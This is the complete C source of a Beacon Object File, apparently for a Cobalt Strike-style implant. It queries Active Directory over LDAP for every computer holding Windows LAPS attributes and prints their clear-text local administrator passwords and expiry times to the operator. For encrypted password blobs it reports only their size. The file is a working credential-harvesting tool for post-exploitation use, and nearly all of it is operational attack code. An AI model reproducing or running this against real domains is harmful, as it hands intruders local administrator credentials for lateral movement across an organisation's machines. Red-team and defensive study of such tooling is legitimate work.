/*
 * bof-laps2dump
 *
 * Read Windows LAPS (the 2023 schema) passwords from AD.  Windows LAPS keeps
 * the clear-text password in msLAPS-Password and an optional DPAPI-NG
 * protected copy in msLAPS-EncryptedPassword.
 *
 * Clear text is printed when the current user has read rights.  Encrypted
 * blobs are only reported (present + size): decrypting them needs the
 * receiving user's DPAPI-NG context and group key, which is not available in
 * a normal BOF token.
 *
 * Read-only LDAP.  Works alongside bof-lapsdump (legacy ms-Mcs-AdmPwd).
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "ldaphelpers.h"

static void dump_clear(LDAP *ld, const char *base)
{
    LDAPMessage *res = NULL, *e;
    PCHAR attrs[6];
    ULONG rc;
    int count = 0;

    attrs[0] = "cn";
    attrs[1] = "msLAPS-Password";
    attrs[2] = "msLAPS-PasswordExpirationTime";
    attrs[3] = "msLAPS-EncryptedPassword";
    attrs[4] = "distinguishedName";
    attrs[5] = NULL;

    rc = WLDAP32$ldap_search_ext_sA(ld, base, LDAP_SCOPE_SUBTREE,
            "(&(objectCategory=computer)(msLAPS-Password=*))",
            attrs, 0, NULL, NULL, NULL, 1000, &res);
    if (rc != LDAP_SUCCESS) {
        bof_error_ldap("Windows LAPS clear-text search", rc,
                       "cannot enumerate computers with msLAPS-Password");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "\n[clear-text msLAPS-Password]\n");
    for (e = WLDAP32$ldap_first_entry(ld, res); e; e = WLDAP32$ldap_next_entry(ld, e)) {
        struct berval **cn = WLDAP32$ldap_get_values_lenA(ld, e, "cn");
        struct berval **pw = WLDAP32$ldap_get_values_lenA(ld, e, "msLAPS-Password");
        struct berval **exp = WLDAP32$ldap_get_values_lenA(ld, e, "msLAPS-PasswordExpirationTime");

        if (pw && pw[0]) {
            BeaconPrintf(CALLBACK_OUTPUT, "  %-32s ",
                         (cn && cn[0]) ? cn[0]->bv_val : "(unnamed)");
            bof_ldap_print_value(pw[0]);
            if (exp && exp[0])
                BeaconPrintf(CALLBACK_OUTPUT, "  (expires %s)", exp[0]->bv_val);
            BeaconPrintf(CALLBACK_OUTPUT, "\n");
            count++;
        }
        if (cn) WLDAP32$ldap_value_free_len(cn);
        if (pw) WLDAP32$ldap_value_free_len(pw);
        if (exp) WLDAP32$ldap_value_free_len(exp);
    }
    WLDAP32$ldap_msgfree(res);
    BeaconPrintf(CALLBACK_OUTPUT, "  computers with clear text: %d\n", count);
}

static void dump_encrypted(LDAP *ld, const char *base)
{
    LDAPMessage *res = NULL, *e;
    PCHAR attrs[4];
    ULONG rc;
    int count = 0;

    attrs[0] = "cn";
    attrs[1] = "msLAPS-EncryptedPassword";
    attrs[2] = "msLAPS-PasswordExpirationTime";
    attrs[3] = NULL;

    rc = WLDAP32$ldap_search_ext_sA(ld, base, LDAP_SCOPE_SUBTREE,
            "(&(objectCategory=computer)(msLAPS-EncryptedPassword=*))",
            attrs, 0, NULL, NULL, NULL, 1000, &res);
    if (rc != LDAP_SUCCESS) {
        bof_error_ldap("Windows LAPS encrypted search", rc,
                       "cannot enumerate computers with msLAPS-EncryptedPassword");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "\n[encrypted msLAPS-EncryptedPassword]\n");
    for (e = WLDAP32$ldap_first_entry(ld, res); e; e = WLDAP32$ldap_next_entry(ld, e)) {
        struct berval **cn = WLDAP32$ldap_get_values_lenA(ld, e, "cn");
        struct berval **blob = WLDAP32$ldap_get_values_lenA(ld, e, "msLAPS-EncryptedPassword");
        struct berval **exp = WLDAP32$ldap_get_values_lenA(ld, e, "msLAPS-PasswordExpirationTime");

        if (blob && blob[0]) {
            BeaconPrintf(CALLBACK_OUTPUT, "  %-32s %lu byte(s)",
                         (cn && cn[0]) ? cn[0]->bv_val : "(unnamed)",
                         (unsigned long)blob[0]->bv_len);
            if (exp && exp[0])
                BeaconPrintf(CALLBACK_OUTPUT, "  expires %s", exp[0]->bv_val);
            BeaconPrintf(CALLBACK_OUTPUT, "\n");
            count++;
        }
        if (cn) WLDAP32$ldap_value_free_len(cn);
        if (blob) WLDAP32$ldap_value_free_len(blob);
        if (exp) WLDAP32$ldap_value_free_len(exp);
    }
    WLDAP32$ldap_msgfree(res);
    BeaconPrintf(CALLBACK_OUTPUT, "  computers with encrypted blob: %d\n", count);
}

void go(char *args, int alen)
{
    char base[512];
    LDAP *ld;
    ULONG rc;

    (void)args; (void)alen;

    BeaconPrintf(CALLBACK_OUTPUT, "================ Windows LAPS (2023 schema) ================\n");

    ld = bof_ldap_open_ex(&rc);
    if (!ld) {
        bof_error_ldap("ldap_init/bind", rc,
                       "cannot reach or authenticate to a domain controller");
        return;
    }
    if (bof_ldap_default_nc_ex(ld, base, sizeof(base), &rc) != 0) {
        bof_error_ldap("rootDSE defaultNamingContext", rc,
                       "cannot read the domain naming context");
        WLDAP32$ldap_unbind(ld);
        return;
    }

    dump_clear(ld, base);
    dump_encrypted(ld, base);

    WLDAP32$ldap_unbind(ld);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "\n[*] msLAPS-EncryptedPassword requires the DPAPI-NG group key "
                 "and the authorized decryptor's context\n");
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] legacy LAPS (ms-Mcs-AdmPwd) is handled by bof-lapsdump\n");
}
